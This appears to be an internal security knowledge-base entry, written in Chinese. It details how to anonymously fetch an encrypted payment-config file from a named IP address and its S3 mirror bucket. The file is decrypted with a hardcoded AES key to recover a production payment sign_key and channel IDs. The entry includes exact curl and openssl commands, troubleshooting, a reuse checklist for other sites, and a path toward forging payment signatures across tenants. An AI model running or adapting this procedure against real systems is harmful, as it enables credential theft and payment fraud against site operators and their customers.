# 裸 IP 静态承载机 /hall/api/**/default.json 匿名对象面 → 生产支付 sign_key（siteCode=30086 实例）

同族基线见 kb#14226（134.49.235.232:18029 / siteCode 1338，含 route 枚举 104→12、桶写六路判否）、
kb#13524（134.49.236.17:18029 明文直出，signKey 前缀 fc361cdb… 跨租户复用线索）、
kb#14159（前端硬编码 AES 解密 /cocos/config_data.json）。
本条增量：**140.150.9.218:18090 这台静态承载机 + 其 S3 镜像桶 68tl5i-30086-ppp 同时泄露同一份财务配置**，
且 S3 侧是**明文**，OSS 与 S3 双向互证（sha256 逐字节一致），另给出只读边界与负面对照。

## 1. 前置条件
- 目标主机 / 桶公网可达，响应头带 `Server: AliyunOSS`、`x-oss-object-type: Normal`（说明是对象级静态件，不是动态网关）。
- 零账号、零 Cookie、零 Token、零签名 —— 匿名 GET 即可。
- 工具：`curl`（`-sk`，自签证书）+ `openssl`（AES-128-ECB）。有系统代理时必须 `--noproxy '*'` 直连。
- 目标站点 siteCode 与租户绑定（本例 30086）；S3 镜像桶名形如 `<rand>-<siteCode>-ppp.s3.ap-east-1.amazonaws.com`。

## 2. 请求与判定（三步，全部只读）

### 2.1 OSS 对象面取证
```
GET /hall/api/finance/payTypeV4/default.json HTTP/2
Host: 140.150.9.218:18090
User-Agent: <UA>
（无 Cookie / 无 Authorization）
```
命中回显：
```
HTTP/2 200
content-type: application/json
content-length: 1792
server: AliyunOSS
x-oss-object-type: Normal
etag: "205…96EFE86351079E62FD1F9B6CC80"
content-md5: IFwpbv6GNRB55i/R+bbMgA==

<纯 base64 密文，无 JSON 结构>
```
判据（三值一致才说明是真实对象级静态件，排除伪造 200 / 缓存页）：
`etag` == `content-md5`(base64 解码) == 本地 `md5sum 正文`。

### 2.2 离线解密（pig4cloud 前端默认 key）
```bash
curl -sk --noproxy '*' -o payTypeV4.b64 \
  "https://140.150.9.218:18090/hall/api/finance/payTypeV4/default.json"
tr -d '\n' < payTypeV4.b64 > body.b64
openssl enc -d -aes-128-ecb -K 7468616e6b732c70696734636c6f7564 -a -A -in body.b64 -out payTypeV4.json
```
`-K` 的 hex 即 ASCII `thanks,pig4cloud`（前端 bundle 内硬编码，非暴力破解）。
解密结果（本实例，sign_key 已脱敏）：
```json
{"code":1,"data":{
  "payKind":{"charge_rate":"1%","id":300082,"name":"数字货币",
             "payCurrency":["USDT","BTC"],"payTypeCnt":2,
             "list":[{"payplatformid":600188,"payname":"NO钱包"},
                     {"payplatformid":720188,"pay_type_name":"…"}]},
  "sign_key":"<REDACTED>"},
 "siteCode":"30086"}
```
判定：解出合法 JSON 且末尾 PKCS#7 pad 严格成立 → key 正确、密文完整。
价值：`sign_key`（生产支付签名密钥）+ `payplatformid` + `charge_rate` = 充值下单/回调签名的完整参数语料，
属凭据泄露，而非普通配置展示。

### 2.3 S3 镜像桶明文直出（免解密，最强佐证）
```bash
curl -sk --noproxy '*' -D s3.hdr -o s3_payTypeV4.json \
  "https://68tl5i-30086-ppp.s3.ap-east-1.amazonaws.com/hall/api/finance/payTypeV4/default.json"
sha256sum payTypeV4.json s3_payTypeV4.json   # 应 IDENTICAL
```
回显：`HTTP/1.1 200`、`Server: AmazonS3`、`x-amz-server-side-encryption: AES256`、`content-length: 1331`，正文为**明文 JSON**，
`sign_key` 与 OSS 密文解密结果同值，sha256 = `b66c6bce04e4f785537a0155449b666555b835ae2bd82d8c43b34401d27e557d`。
⇒ “前端密文”只是读取约定，不是访问控制；即便不会解密也能直接拿到密钥。

## 3. 必做阴性对照
```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  "https://140.150.9.218:18090/cocos/qaRndk3z9.json"
# 期望：404 + 310（SPA 回落页，固定 ETag EFC88B8CF48643A977DEE8EBEE5AAE3E）
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  "https://68tl5i-30086-ppp.s3.ap-east-1.amazonaws.com/?list-type=2"
# 期望：403 AccessDenied（桶不可列举）
```
作用：证明是**逐对象 ACL 的定向泄露**，不是桶公开/通配；否则把整个桶的结论套上来就错了。

## 4. 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 200 但 etag≠正文 md5、content-type 是 html | 走了系统代理（平台 ALL_PROXY）拿到代理页 → 加 `--noproxy '*'` |
| 401/403/TLS EOF | 目标必须有 SNI 或直连；证书自签需 `-k`；代理对这类 host 常握手 EOF |
| base64 解出空/乱码 | 正文有换行未 `tr -d '\n'`；或密文其实是明文（先看 content-type） |
| pad 校验失败 | key 错（必须正好 16 字节 `thanks,pig4cloud`）；不要试其它缩写 |
| 同路径 404/310B | 该站未把 finance 路由静态化（同族站点差异大，别照搬结论）；改用 route 枚举（kb#14226 §6） |

## 5. 边界与升级路径
- 本实例**只证明只读泄露**：匿名可读生产 sign_key + 充值渠道配置；未取得会话、未取得后台、未取得服务器权限。
- 未做主动验活：没有向动态网关投递自签请求验证“签名被接受”（该主机未登记/审批，归另一意图）。值的真实性由
  「OSS 密文解密」与「S3 明文逐字节一致」双重佐证，不依赖动态侧。
- 若后续获准：sign_key + payplatformid + onlineOrderEffectiveTime 可用于复算下单/回调签名（参见 kb#13848 的验签层判据
  与 kb#8896 的「验签已过 / 会话门在前」区分方法），但必须现取现用 —— signKey 随构建轮换，勿抄历史值。
- sign_key 前缀 `fc361cdb…` 与 kb#14226 / kb#13524 记录的多租户值逐字符相同 ⇒ 疑跨租户共用同一密钥，
  一旦用于伪造签名，影响面是整个白标 SaaS 的支付链路，不止单站。

## 6. 复用清单
1. 拿站点/静态承载机（大厅前端、`/cocos/config_data.json` 解出的 oss_domain/lobby_domain，或裸 IP 高位端口）。
2. 打 `/hall/api/finance/payTypeV4/default.json`，三值一致即成立。
3. `openssl enc -d -aes-128-ecb -K 7468616e6b732c70696734636c6f7564 -a -A` 解密，取 `data.sign_key`、`payKind.list[].payplatformid`。
4. 同路径打 `<rand>-<siteCode>-ppp.s3.ap-east-1.amazonaws.com` 取明文，sha256 互证。
5. 跑阴性对照（随机 `/cocos/qaRnd*.json` 404/310B；S3 列桶 403），再决定是否往外扩。